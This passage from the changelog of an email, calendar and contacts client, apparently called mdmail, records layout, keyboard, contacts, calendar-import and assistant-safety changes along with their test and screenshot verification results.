  screens in light and dark, and the app never came to the front.

## v32-pin3 (2026-12-03)

- Pin `mdshared-ui`, `mdshared-app` and `mdshared-text` to `3d1bae2`. The toolkit range contains the envelope glyph, the two optional Dropdown behaviors and PropGrid typography. `Dropdown::selected()` keeps its `Option<usize>` signature. mdmail has no callers on that widget.
- Contact detail and Recent mail use PropGrid measurement and drawing with 11 px muted labels and notes and 12 px muted icons. Email address rows use `glyph::MAIL` beside their address type.
- The Add reminder dropdown starts with muted placeholder text and opens directly on reminder presets. Existing reminder rows keep the No reminder removal action. The repeat list uses one Custom entry that can be chosen again to reopen the rule.
- Tab and Shift+Tab traverse dropdowns in the event editor, custom repeat, task panel, and calendar import and subscription dialogs. Dragging away before release gives up dropdown focus. Choosing an end condition focuses its date or count field, or the repeat interval for Never.
- All 39 probes passed across 12 background mockshots. Mockshots and interaction captures in both themes are in `../review/img/v32-pin3/`. Demo interaction checks cover custom repeat re-selection, reminder presets and removal, drag-off, and keyboard navigation. No live Stalwart writes were needed.
- `cargo test --locked` passed 2,023 unit tests and the version-resource integration test, with 25 ignored. The release build had zero warnings.

### v32-pin3 keyboard review and merge of origin/main c5a3285

- Tab exits either end of the task pane and hands focus to the window. Pending edits still save when focus leaves. The modal event editor and calendar dialogs keep their own Tab cycles.
- Keyboard picks keep the dropdown focused. If a reminder is added or removed, focus follows the remaining reminder control. Custom repeat Ends moves focus to its companion input.
- Closed dropdowns pass Ctrl+Enter, Escape, Tab, F6 and window shortcuts through. Arrow keys and ordinary typing cannot change a closed dropdown or reach calendar navigation.
- The merged `cargo test --locked` run passed 2,076 unit tests and two integration tests, with 30 ignored.
- The background demo checked both directions out of the task pane, saving a note while tabbing out, keeping the chosen repeat focused, Ctrl+Enter, F6, and the event editor’s modal Tab cycle in both themes.

## v32-lows

- Keep the active and parked draft IDs available to cleanup workers. A retry reads the current protections before reading a draft and again before destroying it. Incremental quote tracking verifies the inserted text and falls back to tracking the actual change.
- Undo only folds an unlisted message into a row when the current filter can match it. Shared row controls check every cached conversation member. Conversation Delete and Spam Undo check current Trash or Junk memberships in the account write queue, guard the restore with the Email state, and report skipped messages.
- Escape closes an open calendar list and keeps the dropdown focused. Files previews show global toasts and give Ctrl+Z to the latest app action while its Undo is offered. The WebView stays hidden until the previous preview's blank navigation completes.
- Pending Share and CalendarEvent notice acknowledgements are saved with notification history and retried when the matching login connects.
- Loopback Stalwart verified protected draft retirement, Delete and Spam Undo after a later move, and restart during a notice acknowledgement retry. Both fixture accounts matched their original object IDs after cleanup. Background light and dark review images are in `../review/img/v32-lows/`.

### v32-lows merge review

- Conversation Delete and Spam Undo check that each message still belongs to Trash or Junk and send per-folder patches. They restore the original memberships and keep any folders added in the meantime. Account-wide Email state changes no longer invalidate the Undo.
- Files previews replace a WebView whose clear fails or times out after two seconds. A renderer exit during preview shows the fallback. Recovery adds all recovered draft IDs to the protected set before any saves start.

## v33-parity (2026-12-04)

- Re-checked the 98 open rows at main `cb34cd1` against Rust call sites and the catalogue's Bulwark references and lane notes. Before, 181 done, 54 partial, 39 missing, 5 unverified and 65 wont-do. After, 255 done, 23 partial, 1 missing, 0 unverified and 65 wont-do. Rows already done or wont-do were kept. Confirmed the existing conversation grouping row against the collapsed-query code and the demo.
- Dumped all 15 Settings pages with the current debug build in mockups mode on a throwaway profile. The window stayed in the background. The provider rows were demo fixtures. No Credential Manager or real Claude CLI access.
- Updated the active backlog in ROADMAP.md and GAPS.md. The coordinator's briefs folder holds the remaining lanes in priority order. The catalogue and privacy checks passed. No code or build inputs changed, so cargo test was skipped.

## v33-pin4 (2026-12-04)

- Pin `mdshared-ui`, `mdshared-app` and `mdshared-text` to `d9b4e7cfee970fca9cdfaf43f49809e25484f00e`. The toolkit adds child-window reveal writes, keyed blended fills and batched text-area geometry without changing a public signature used by mdmail.
- Composer spelling selects intersecting words by visible byte range and queries their geometry as a batch. The folded-quote pill measures only enough rows to reach its docked position. Inline thumbnails still follow image references anywhere in the draft.
- Render-only composer timing used spelling snapshots, an open quote with 3,000 lines and a 104,871-byte wrapped paragraph. The first pass measured typing at 127.3/153.7 → 33.3/35.8 ms and scrolling at 451.0/473.1 → 36.9/38.8 ms (median/p95). In reverse action order, typing was 157.2/169.0 → 31.6/33.6 ms and scrolling was 451.6/598.8 → 36.6/37.3 ms. Input handling, dictionary work, screenshots and presentation were outside the timed draw.
- Use the toolkit's keyed rounded fill for the folder drop mark. On simulated Mica the Settings row's existing snapshot fade and direct-fill background both stepped by at most two levels per frame. Direct fill with ordinary icon and text drawing shifted label pixels by up to 170 levels in light and 39 in dark. The Settings rows keep the snapshot fade. Toolkit ask: expose premultiplied text and icon drawing through Painter, including safe handling of the frost marker.
- Use toolkit `BOX`, `CLOCK`, `FILTER`, `GEAR`, `LOCK` and `SHIELD`. The existing key orientation and the assistant's two-spark mark match the mockups.
- The first toolkit build exposed an empty parent bitmap for one WGC frame as reader and card WebViews returned from a popup. It happened with priming on in 5 of 24 repeated-park trials, one separate reader menu and one card menu. With priming off it happened in 4 of 12 accepted light repeated-park trials. Draw the existing still through the returning frame, including all its damage pieces. The corrected no-prime matrix recorded zero short excursions in 94 accepted captures. Reader and card GDI priming calls are removed. Their stills and the menu fade linger are needed for the transition.
- Files keeps its park and show priming, plus the preview still and whole-slot draw on entry. Large PDF startup flashes affected 4 of 6 light and 4 of 6 dark trials with priming, and 3 of 6 in both themes without it. The recordings show the PDF startup colours and loading toolbar. No Files-list flash was identified in the guarded A/B. Each theme-switch surface ran six trials in each direction.
- Windows automation adds a thread-local activation and focus veto for native WebView2 requests. Three early trials triggered the foreground watcher and were excluded. WGC could not start on a private desktop. The guarded comparison used throwaway profiles at 100% scale. Focused Mica and visible-to-visible child moves were outside the capture coverage.
- Mockshot passed 85 of 85 probes across 20 light and dark screens. See `../review/img/v33-pin4/index.md` for the frame evidence, before and after screenshots, and raw timing samples.

### v33-pin4 review

- Compared guarded light and dark WGC recordings at 100% scale. The baseline uses `aaf3849` rebuilt with the automation focus veto as its only source change. The installed `mdmail.exe` was copied and hashed for provenance. Each move case records the native child rectangles before and after the action.
- Opening or widening Assistant first parks the shown HTML pages with their stills in their original slots. The parent then paints the dock while the native pages are parked. The stills are cropped at their captured scale through the return frame. The move cases include both splitters, sidebar folding and unfolding, opening, closing and resizing Assistant, and scrolling an expanded HTML conversation card.
- Main, the original branch and the delivered release recorded 0/22, 1/22 and 0/22 Assistant opening flashes. Resize recorded 1/44, 1/44 and 4/44, including three widening and one narrowing flash in the delivered run. A brief clip on Assistant close occurred in 12/22, 14/22 and 16/22. Both splitters, sidebar fold and unfold, and conversation scroll were clear in all three builds. Both parked-theme variants had zero blank returns in 24 trials per variant per build.
- The delivered resize path reduces the nine flashes recorded with the opening-only workaround. Direct native hiding introduced blank returns. Keeping the pages offscreen throughout the transition avoided blank slots in all 66 Assistant opening and resize recordings. Remaining resize flashes are documented in `../review/img/v33-pin4/index.md`.
- Spelling keys its cached marks on the document caret and its screen rectangle from the text draw. A regression test scrolls an 18 px text viewport with both scrollbars absent and checks both a line change and a two-pixel scroll.
- Toolkit ask for #215. When a visible child moves or shrinks, write the current parent bitmap into the exposed strip of its old slot before applying placement. Exclude pixels occupied by other visible children.
- The full suite passed 2,197 unit tests and two integration tests, with 38 ignored. Release built with zero warnings and all 20 light and dark mockshot probes passed.

### v33-pin4 pin11 validation

- Merged `33d0545`, then the small-window and AI rail tips `242acd1` and `ed5e78f`. Kept the toolkit pin and the upstream accessibility feature, layout, and input changes.
- Restored direct Assistant layout. Scoped the GDI write to freshly drawn parent strips exposed by Assistant opening and resizing, sidebar dragging, and conversation scrolling. The native adapter clips the write to the area outside its now-positioned children. Close uses main's move-before-present order without adding a still or primer to that path.
- The two guarded runs per build on `ed5e78f` main and the candidate gave 3/44 and 4/44 opening flashes, 8/88 and 4/88 resize flashes, and 12/44 and 21/44 close clips. Main's two close runs were 5/22 and 7/22. The candidate ran 9/22 and 12/22. The older `aaf3849` close runs measured 12/22 and 15/22. The close clip remains a follow-up and the evidence did not establish parity. Pin10 remains installed while the pin11 promotion is held.
- The list splitter and card scroll each recorded 2/24 on main and 1/12 on the candidate. The sidebar splitter and fold/unfold had zero flashes. The candidate had no blank Assistant returns in 132 opening and resize captures. Raw timelines, crops and mockshots are in `../review/img/v33-pin4/index.md`.
- The full suite passed 2,295 unit tests and both integration tests, with 43 ignored. The release built with zero warnings. Both use the dedicated lane target and throwaway test state.

### v33-pin4 pin12 isolation

- Restored the reader and conversation-card priming, still handling, and call sites from `ed5e78f`. The only runtime differences are the `d9b4e7c` toolkit pin, the keyed folder drop mark, batched spelling geometry, the spelling cache scroll key, and the toolkit glyphs. The foreground veto was added to the benchmark copies only.
- Guarded main recorded 2 and 3 opening flashes per 22, 1 and 2 resize flashes per 44, and 7 and 14 close clips per 22. The candidate recorded 2 and 2 openings, 4 and 4 resizes, and 6 and 12 closes. Opening and close were within the main spread when pooled. Resize exceeded both main runs with main's app code restored. No further workaround was applied and pin10 stays installed.
- The capture JSON, timelines and crops are in `../review/img/v33-pin4/index.md`. Raw captures were kept on D with the same 96 dpi, fixture, and background guard on every run.

## v33-airail

- The Assistant button sits above Notifications and shows its selected state while the Mail panel is visible. Its click and keyboard activation share Ctrl+Shift+Y, including focus and the pending-approval close prompt.
- The rail follows saved provider settings, including API key presence, keyless OpenAI-compatible endpoints and Claude Code executable discovery. Settings Save, import and reset refresh the rail immediately. Demo mode keeps the Assistant available.
- At the merged 520 × 480 minimum, the rail still leaves 54 px between Admin and Assistant with both enabled. The pinned toolkit has no sparkle glyph, so the rail shares mdmail’s existing Assistant panel icon.
- Tests cover changes to saved configuration with a fake keystore and CLI. The light and dark mockshot probes cover rail geometry, keyboard and pointer activation, returning from Calendar, composer blocking and pending approvals.

- The reader's shared top bar puts the Assistant drawer toggle after More and above the open panel. The configured button also appears over an empty reader. Under the Below Subject preference, message actions stay below the subject and the drawer keeps its top-right position.
- The drawer uses a right-facing version of the toolkit's sidebar outline. The current pin has a left-sidebar glyph. The next pin's `HALF` is a split circle and `WINDOW` has a horizontal title divider.
- Review fixes clip the scrolling toolbar, attachment controls and embedded mail pages to the reader viewport. The fixed bar owns its entire hit area. A click that dismisses the Provider menu leaves the panel open.
- Assistant visibility uses credential metadata and the provider picker's configuration rules. OpenAI-compatible services can work without keys, including on LAN hostnames. Credential migration and origin checks remain in their existing settings and request paths.
- WebView link events keep the source card's tag through both navigation callbacks. The background CDP test covers a visible card link with the main HTML body collapsed and scrolled out.

- The compact reader reserves space for the drawer before measuring toolbar overflow. Both toggles show the open request while the panel is hidden by width and prompt the user to widen the window without changing any pending approval.

## v33-smallwin — small-window mail layout

- Mail folds the folder sidebar at 900 logical pixels and switches to a single pane below 760. The strip can temporarily expand to reach nested folders. A click or Enter opens the full-width reader. Back and Escape bring back the selected row. Widening restores the saved splitters and the manual fold preference.
- The reader and list headers, Calendar view selector and date controls, Contacts list and detail actions, and Files toolbar and selection actions fit their available width and feed overflow into More. The assistant uses the available width down to its minimum.
- The toolkit could provide a width-aware command bar that takes measured action widths and priorities, preserves display order, and exposes a keyboard-focusable More anchor with the overflow actions.
- Windows verification passed 2,205 unit tests and two integration tests, with 38 ignored, and a warning-free release build. All 32 mockshot probes passed across ten light and dark captures at 1280, 900, 700 and 520 logical pixels. The background demo verified splitter restoration, focus transitions, assistant fit, and keyboard selection of overflowed actions in all four views. Review images are in `../review/img/v33-smallwin/`.

### Small-window review round

- Mail enters folded and single-pane layouts at the original thresholds and widens out of them at 916 and 776 logical pixels. Startup reads the restored window's native client size before the first draw.
- Width can hide the assistant without closing it or answering approvals. It reappears without taking focus. Restoring a split preview preserves the assistant run and previews a highlighted draft without activating the composer.
- Escape closes the active popup first and respects the focused search field, assistant and composer. Alt+Left and Back return from the full-width reader. A composer that replaces the reader keeps its own Escape close and draft-save behavior, and Alt+Left leaves the composer in place.
- Reader toolbar stops share reader shortcuts and leave the tab order when scrolled out of view. More refreshes the displayed read action and invokes the explicitly chosen mark. Report phishing keeps its selection menu when enabled. Files selection menus close when their pinned selection changes and validate the same file IDs at dispatch.
- The full Windows suite passed 2,214 unit tests and two integration tests, with 38 ignored. The release build had zero warnings. All 32 mockshot probes and the focused review interactions passed in the background Windows demo in light and dark at 100% scaling. Captured the compact first frame restored at 520 × 560. Review images are in `../review/img/v33-smallwin/round2/`.

### Small-window regression recheck

- Mail shortcuts, menus and palette commands follow the visible list selection when the reader is hidden. The retained reader remains available as context for the assistant.
- The layout coalesces Windows scale and resize events before evaluating widths. The assistant preserves the search field's IME and reappears when it has 16 logical pixels beyond its minimum.
- Clicking the highlighted draft after widening opens the composer. Holding Escape closes nested menus one level at a time. Alt+Left dismisses the reader's Move picker and returns to the list.
- Windows verification passed 2,220 unit tests and two integration tests, with 38 ignored. The release build had zero warnings. All 32 mockshot probes and the focused interactions passed in light and dark, with the demo windows in the background. The scale-event sequence and IME ownership were tested in the suite. Review images are in `../review/img/v33-smallwin/round3/`.

### Small-window approval and selection recheck

- The assistant drops focus and discards its hit targets when the layout omits the panel, including while the DPI resize is settling. A card action needs controls from the last draw and a fresh-action delay. Hiding keeps approvals pending, and revealing a card starts its delay again.
- Selection More shares the visible buttons' conversation scope. Reply, Reply All and Forward require one target. The palette closes when the target or its scope changes, and Mail menus close when the layout switches between split and single pane.
- The reader refreshes its retained star and tags independently of which pane receives commands.
- Toolkit ask for markdown-shared-rs. Expose a successful-present callback with the frame's damage so the app can confirm the OS accepted the drawing.
- Windows verification passed 2,225 unit tests and two integration tests, with 38 ignored. The release build had zero warnings. All 60 probes passed across 14 light and dark screens. In the background demo, releasing a held press and pressing Enter, Space or clicking at the old location left the hidden approval pending. The suite also simulated the DPI transition. Review images are in `../review/img/v33-smallwin/round4/`.

### Small-window popup and focus recheck

- The window routes popup input before the assistant, including toast buttons. It records assistant controls after painting Search Filters, dropdowns, menus, the notification centre, tooltips, toasts and popup fades. Dialogs and field menus own input while open. Calendar and composer date pickers are in views that exclude the assistant.
- Covering or scrolling a card out drops its readiness and cancels a held press. Exposing it starts the action delay on the new drawing. The focused assistant keeps Escape during geometry changes, and a restored panel registers its F6 stop when drawn.
- The archived build of origin/main at aaf3849 reproduced the Search Filters click-through at 710 logical pixels with a simulated approval. The Filters panel was visible over the button, and clicking that point approved the demo action.
- Windows verification passed 2,228 unit tests and two integration tests, with 38 ignored. The release build had zero warnings. All 85 probes passed across 22 light and dark screens with background windows. The focused demo verified that Search Filters kept the approval pending, Undo received the click over the assistant prompt, and the first F6 reached the restored panel. Review images are in `../review/img/v33-smallwin/round5/`.
- Assistant keyboard recheck. Window overlays get first refusal, then the focused assistant and its menus. Mail shortcuts resume when focus returns to Mail. The release passed 2,228 unit tests, two integration tests and 85 light and dark background probes, with zero build warnings. The keyboard checks and before-and-after captures are in `../review/img/v33-smallwin/round6/`.
- Follow-up. When the focused assistant declines a key, let Ctrl+K and Ctrl+1–4 reach the window while keeping Mail shortcuts with the assistant's keyboard scope.

## v33-contacts (2026-12-04)

- G-011 adds recent mail and upcoming events to the contact detail. Mail pages show up to five results from the active mail account and check every saved contact address against From, To, Cc and Bcc. Each page reads at most 75 envelopes, excludes drafts and offers a reload if the query changes while paging. The reader opens the exact message ID.
- Upcoming events follow Bulwark's five-result, one-year window. The calendar query filters by participant where supported and reads up to 500 candidates. Rows link to the matching occurrence. Related people resolve by UID, address or full name within the active Contacts account and the source contact's address books. Duplicate matches offer a chooser and missing names offer a prefilled contact editor.
- The Windows test suite passed 2,201 unit tests and both integration tests, with 39 ignored. The loopback test ran separately. It used Alice's existing Bob contact, clicked two delivered messages through the painted contact page and loaded both in the reader, and verified the temporary calendar event's activity link. Cleanup restored the same fixture IDs. Counts in order of mail, submissions, mailboxes, cards, address books, calendars and events were Alice `[12, 31, 6, 3, 1, 1, 0]` and Bob `[7, 42, 5, 2, 1, 1, 0]`.
- The release build emitted zero warnings. All 12 light and dark mockshot probes passed. Background mockshots and the paging, reader, event and related-person interaction captures are in `../review/img/v33-contacts/`. The lane uses the pinned toolkit.

### v33-contacts review round

- Contacts loads advertised shared address books and tracks each card's source account. Activity, reader and calendar navigation, related lookup and contact writes use that account. Mail and Calendar sections stay empty when the source account lacks the corresponding capability.
- Activity caches the last selections for 45 seconds. Separate request tickets prevent stale pages from replacing the preview and let another contact load independently. Keyboard paging holds focus on the header while loading and moves it to the first result or a paging control. Calendar pushes invalidate the affected accounts and opening an event checks the latest occurrence.
- The related-person editor filters writable books and rechecks the chosen book before saving. Recovering a missing UUID keeps that UID. Edits patch only changed relation entries and retain untouched relation types and name metadata.
- Full Windows tests passed 2,211 unit tests and both integration tests, with 39 ignored. The deeply nested quotes timing test passed. Local Stalwart exposed no shared address book, so the live check used separate Alice and Bob logins. Bob-only mail stayed out of Alice's contact activity. The test confirmed both delivered messages, event revalidation, UID recovery and preservation of the untouched relation and name. Cleanup restored the same fixture IDs and counts as the first round.
- The release build emitted zero warnings. All 26 probes passed across eight background light and dark mockshots. Review images and interaction captures are in `../review/img/v33-contacts/round-2/`.

### v33-contacts second review round

- Activity checks current account grants before showing cached results. Mail and calendar pushes invalidate the named accounts. Results expire 45 seconds after fetch, and a changed or deleted card drops its previous activity and requests. Calendar refreshes restore keyboard focus by occurrence ID or hold it on the section heading.
- A revalidated shared occurrence can open while the rest of Calendar loads or when the primary load fails. Sender photos are indexed by source account and email address.
- The contact editor patches only changed JSContact properties and entries. Export writes all enabled RELATED types. Preserving unknown properties in vCard import remains a separate follow-up.
- Windows tests passed 2,219 unit tests and both integration tests, with 39 ignored. On loopback Stalwart, Alice's mail push invalidated the loaded timeline, a RELATED-only edit evicted the contact's pending activity, and saving preserved a concurrent phone change and every phone feature. Alice and Bob's fixture IDs and counts matched their starting snapshots after cleanup.
- The release build emitted zero warnings. All 56 probes passed across 12 background light and dark mockshots. Review images are in `../review/img/v33-contacts/round-3/`.

### v33-contacts third review round

- Calendar checks the source grant before opening or displaying a contact event preview when the bulk calendar load is unavailable. Calendar pushes for that account clear the preview and its selection.
- Contacts updates existing structured components in place and sends leaf patches for changed values. Mail and Calendar activity each allow one worker per account and one queued refresh. Activity waits for a successful source-account read started after the contact save or deletion.
- Personal sender photos use the login's primary Contacts account. Shared mail rows still use their source account.
- Windows tests passed 2,224 unit tests and both integration tests, with 40 ignored. The nested-quotes timing test passed. On loopback Stalwart, a city edit preserved the apartment component, a given-name edit preserved surname metadata, and a number edit preserved a concurrent phone label. Both logins supplied distinct stored photos for the same address. Since the fixture uses one primary ID for Mail and Contacts, the split ID was modeled in the local lookup. Cleanup restored the original fixture IDs and counts.
- The release build emitted zero warnings. All 56 probes passed across 12 background light and dark screens, and both click-throughs passed. Review images are in `../review/img/v33-contacts/round-4/`.

### v33-contacts fourth review round

- Cold event previews require calendar metadata before offering edits. Revoking their source grant clears the preview and closes a matching editor. Sender photos require the chosen account's current Contacts grant.
- Contact saves replace affected arrays from a fresh ContactCard read, preserving concurrent changes to the other components. The write uses `ifInState` and retries one state mismatch. Map entries still use field paths, and adding a city carries forward the street shown for a full-only address.
- A written contact stays closed to edits until its targeted read completes. A failed read shows an inline error and Retry for that contact.
- Windows tests passed 2,226 unit tests and both integration tests, with 40 ignored. The Alice loopback save preserved a concurrently updated surname component and phone label, kept the apartment, and retained the full-only street after adding a city. The request log showed whole arrays at `name/components`, `addresses/a/components` and `addresses/only/components`, a leaf at `phones/p/number`, and the state precondition. Cleanup restored the starting fixture IDs and counts.
- The release build emitted zero warnings. All 64 probes passed across 14 background light and dark screens. The contact save round-trip and the activity and related-person click-throughs passed in both themes. Review images are in `../review/img/v33-contacts/round-5/`.

### v33-contacts fifth review round

- Contact saves retry one state mismatch only while the affected array properties still match the editor's starting card. A conflict leaves the draft visible. Tests cover an unrelated state change and the deletion of one of two same-named organization units.
- Contact reads take a generation at start. A newer bulk read that returns the card unlocks it and supersedes an older targeted read. An older bulk read cannot unlock a card after a newer write.
- Windows tests passed 2,228 unit tests and both integration tests after a composer interop test passed on rerun. The Alice loopback save rejected a concurrent array change, succeeded after reopening the card, and restored fixture IDs and counts.

## v33-calendar (2026-12-04)

- **S-enableCalendarTasks.** When Tasks is off, the segment, task lists, New task, palette commands, and the L shortcut and its help are hidden. If Tasks was open, the calendar returns to the saved event view on the same date, with focus out of the task field or panel. Turning Tasks on restores access to the existing lists and tasks.
- **G-106.** More > Import from URL opens an address field with the same public HTTP warning as subscriptions. The feed guard checks the endpoint and every redirect, refuses HTTPS downgrades, and bounds and checks the response before parsing. The ordinary import review handles the target calendar, selected events and reminders. A one-time import leaves no subscription. Find a time stays cut.
- **Verification.** The full suite passed 2,204 tests. The release built with zero warnings. The loopback fixture covered a successful fetch, a blocked redirect, an oversized response, a non-calendar response and a 404. Local Stalwart parsed and imported four events into Alice's disposable calendar. After cleanup Alice and Bob each had one calendar and zero events, as before. Alice's subscription records were unchanged.
- **Visual review.** All 45 probes passed across 14 light and dark captures. The release captures used the mockups demo on an isolated profile with the window in the background. Review composites are in `review/img/v33-calendar/`. No toolkit changes were needed.

### Review round 2

- Recurrence expansion checks date and duration arithmetic and stops at the requested window even when a period has no matches. Rules without a count seek to the window. Overrides are indexed by recurrence date, including instances moved into the window from farther away.
- An import accepts up to 1,000 calendar items, eight combined inclusion and exclusion rules and 512 overrides per item, and 128 rules and 4,096 overrides across the file. Selector arrays have their own bounds. Workers validate and format the preview. Timed rows use the grid’s local clock.
- Cancel and Escape close the URL reader and stop its fetch. A 60-second deadline covers DNS, redirects, the response body, and the upload and parse handoff. A late DNS answer or upload cannot start the next stage. A partial import reports each refused link or create on its row and keeps those rows available for retry.
- The Settings rail commits pending task Notes before navigation. New task from the palette focuses Calendar, and Tasks off pauses replay of snoozed task reminders. The assistant omits dedicated task tools and rejects task edits and deletes even when a previous tool list is still active.
- Stalwart’s JSCalendar 2.0 `recurrenceRule` survives import and expands alongside the legacy `recurrenceRules` format. The full suite passed 2,215 tests. The loopback Stalwart check imported six events into Alice’s disposable calendar, including a meeting with Bob and a leap-day series whose yearly interval was 65,535. The calendar grid rendered the leap-day week and the following year’s empty week. After cleanup both accounts had one calendar and zero events. Bob’s mailbox stayed at seven messages, with no scheduling mail for the import.
- The release built with zero warnings. All 95 probes passed across 22 light and dark release captures. The background probes exercised Cancel and Escape during a pending URL read, palette focus from Calendar search, and a Notes edit saved through the Settings rail before toggling Tasks. Composites are in `review/img/v33-calendar/round2/`.

### Review round 3

- The assistant checks raw JMAP calls against the live Calendar Tasks setting when they dispatch. Explicit task methods and task objects are refused. Calendar also saves pending task edits before navigation, including Ctrl+1 to Mail before opening Settings.
- The recurring editor reads the server's singular rule and the legacy array. Edits and “This and following” write back in the event's original format.
- Calendar imports and subscription refreshes accept up to 20,000 simple events per file. Recurrence complexity limits still apply. The calendar displays a notice when expanding a view reaches those limits.
- Cancel and Escape close the URL dialog immediately. The 60-second deadline covers the feed download. A JMAP upload, parse, or OAuth renewal that already started can finish, and the result is discarded if its dialog closed. Events are created only after review.
- Partial imports retain unsubmitted rows across retries. Refused and unconfirmed writes are shown separately. Before retrying an unconfirmed write, the importer looks up its UID and skips or links the event if it already exists.
- Local Stalwart imported 2,000 events into Alice's disposable calendar. An imported weekly series showed Weekly in the editor, and “This and following” split the series at the selected occurrence. The attendee and long-interval leap-day fixture passed again. Bob's mailbox stayed at seven messages, and both accounts returned to one calendar and zero events.
- The full suite passed 2,221 tests, and the release built with zero warnings. All 103 probes passed across 24 light and dark release captures. The window stayed in the background. Composites are in `review/img/v33-calendar/round3/`.

### Review round 4

- With Tasks off, raw JMAP refuses an entire batch containing a calendar or task method before dispatch. The refusal directs the assistant to the typed calendar tools for events. With Tasks on, raw requests keep server-side result references and the original response.
- “This and following” keeps future EXDATEs and modified instances when the rule stays the same. Earlier exceptions stay with the original. The live Stalwart import and split kept the cancelled week absent. Alice and Bob each returned to one calendar and zero events.
- An import write with an unknown outcome stays in the review as “Waiting for result” with retry disabled. Check results confirms a matching UID in the original target calendar. An empty lookup leaves the row waiting. Confirmed refusals can be retried after a UID lookup.
- Agenda uses the viewport below the recurrence notice to determine its scroll limit. Import review supports Page Up, Page Down, Home, End, and dragging the toolkit scrollbar thumb.
- The full suite passed 2,225 tests. The release built with zero warnings, and all 38 probes passed across 14 light and dark captures. The large import probes also dragged to the last row. The window stayed in the background. Composites are under `review/img/v33-calendar/round4/`.

### Review round 5

- Calendar checks uncertain imports automatically after the request ends and a ten-second grace period passes. A matching UID in the original target confirms the write. A missing UID makes the row retryable, and Retry checks the UID again. Manual Check results is still available.
- The Tasks-off raw JMAP gate includes Principal/getAvailability. When moving a series split, exceptions keep their original dates on the successor's schedule, and the save confirmation reports how many were dropped. The import review releases its scrollbar thumb on focus or capture loss.
- All 2,227 tests passed. The release built with zero warnings. All 6 probes passed across 4 light and dark background captures. Composites are under `review/img/v33-calendar/round5/`.

### Merge with v33-contacts

- Calendar can open a read-only shared event preview while the full calendar is loading. It refreshes the Tasks preference when opening Calendar and clears the recurrence notice when a revoked preview leaves no events.
- The merged suite passed 2,256 unit tests and 2 integration tests, with 42 ignored. The release built with zero warnings. All 34 probes passed across 12 light and dark background captures. Composites are under `review/img/v33-calendar/contacts-merge/`.

## v34-aisafety — assistant safety review

- Raw JMAP refuses account-security methods, asks for masked-address delivery changes and unrecognized writes, and scrubs secrets from returned fields. Query deletions resolve their IDs before approval, compare them again at execution, and send the approved IDs explicitly. Folder deletion shows up to eight names, checks descendants again, and uses mailbox state on writes.
- Folder moves and copies to another account require approval. Automatic mail moves, copies, archive, and junk actions report the affected count and destination in the panel. Undo checks the fields the action changed and restores them through the original login. Saving a draft stays automatic.
- Each turn reloads settings. Message subjects stay inside the email context, and changing messages during split-view restoration denies pending approvals. Card actions require fresh input and two verified frames. The send review shows Reply-To and has a disclosure for the prepared HTML links.
- Provider requests redact configured keys. Settings rejects keys in non-secret fields and asks the user to re-enter any key whose saved origin is missing.
- Windows verification passed 2,301 unit tests and two integration tests, with 42 ignored. The release built with zero warnings. All 34 probes passed across eight light and dark captures, with the demo windows in the background. Composites are under `../review/img/v34-aisafety/`.
- Toolkit request for markdown-shared-rs. Expose a successful-present callback with the frame’s damage so card controls can arm after a verified drawing.

### Read-only raw JMAP and approval recheck

- The owner made raw JMAP read-only. Writes, submission methods, write arguments and blob uploads are unavailable. Read requests retain result references, account-security exclusions and normalized secret-field scrubbing. Creating a masked address requires confirmation through the named tool, Settings and the composer.
- Folder review lists the pinned message IDs. The tool removes only reviewed messages or their reviewed folder memberships, and the server must accept an empty-folder deletion. The card explains what happens if new mail arrives. Cross-account copy lists each pinned source ID and subject with the destination login, account and folder.
- Each acknowledged mail batch posts its count, destination and Undo to the retained transcript, including replies that arrive after Stop or timeout. Split-view restoration compares the reader before and after the change, independently of the highlighted passage.
- Memory notes are redacted before serialization. Settings exports scan both settings objects, and the final settings write rejects embedded configured keys. Provider requests keep their field names and refuse a configured key that collides with a protocol token. Composer headers are framed as untrusted email data.
- Merged origin/main at `1f16055`. Windows verification passed 2,313 unit tests and two integration tests, with 43 ignored. The release built with zero warnings. All 46 mockshot probes passed across 14 background light and dark captures. Composites and capture logs are under `../review/img/v34-aisafety/recheck/`.

### Live approvals and credential replay recheck

- Live approval cards require hardware input and two screen-verified frames. The merged pin5 toolkit reports successful presentation before either frame can count. Only background demo sessions can use synthetic input or skip the screen sample.
- Conversation history redacts configured keys when it stores user turns, model turns and tool results. Switching providers after deleting a credential replays the redacted history. Data member names are scrubbed, while fixed protocol fields stay intact.
- Raw JMAP stays read-only. It refuses push subscriptions and result references to sensitive fields. Raw downloads scrub complete JSON before clipping the result, including private keys and verification codes. The assistant inspects attachments up to 16 MiB.
- Folder deletion reviews every folder path and pins the IDs and names of each ancestor. A changed path or parent requires a fresh review. Masked-address approvals label the website and description from the prepared fields.
- Merged origin/main at `3b9f75a`. Windows passed 2,358 unit tests and two integration tests, with 46 ignored. The release built with zero warnings. All 50 probes passed across 14 light and dark captures, with no foreground activation. Composites and the report are under `../review/img/v34-aisafety/round3/`.

### Blob reads, guarded deletion and approval repaint

- Raw JMAP refuses blob objects, Email/parse and Email/get requests for message body values. The named attachment reader and jmap_download share the 16 MiB inspector. Structured text is scrubbed before truncation, and sensitive field stems are blocked in result references.
- Permanent deletion pins each message's mailbox memberships before review. Folder deletion also checks the reviewed paths before each batch and uses the same state-guarded delete. Restored messages and messages outside the approved memberships are preserved.
- A failed or off-screen present clears all armed Assistant controls, even if the damage did not touch a button. Repainted controls are sampled, and rearming takes two verified presents. The activity log receives a redacted display copy of tool results.
- Fetched origin/main at `3b9f75a`, already in the lane. Windows passed 2,366 unit tests and two integration tests, with 46 ignored. The release built with zero warnings. All 50 probes passed across 14 light and dark background captures with no foreground activation. Composites and the report are under `../review/img/v34-aisafety/round4/`.


### Shared redaction, MIME previews and reversible folder deletion

- Provider request payloads and Assistant transcript text use the same redaction boundary. Transcript rows also scrub activity details, selected passages, approval details and reply labels before display.
- Raw message reads and raw JMAP downloads return MIME previews with decoded headers, plain text and HTML. Attachment payloads stay out of the preview. The named attachment reader inspects JSON using the declared part type or filename and reads INI as text.
- Each card control needs two verified samples of its own rectangle. A failed or off-screen present clears armed controls.
- Folder deletion moves reviewed messages to Trash and offers one Undo. The folder is removed only when it is empty and its path still matches the review. Undo restores surviving original folders or falls back to Inbox.
- Fetched origin/main at `3b9f75a`, already included in the lane. Windows passed 2,369 unit tests and both integration tests, with 46 ignored. The release built with zero warnings.
- The first light drawer capture briefly activated on the interactive desktop. The complete rerun launched and verified mdmail on an unswitched private Windows desktop. All 52 probes passed across 14 light and dark captures with no foreground activation. Both reports are under `../review/img/v34-aisafety/round5/`, with the verified composites in `verified/`.


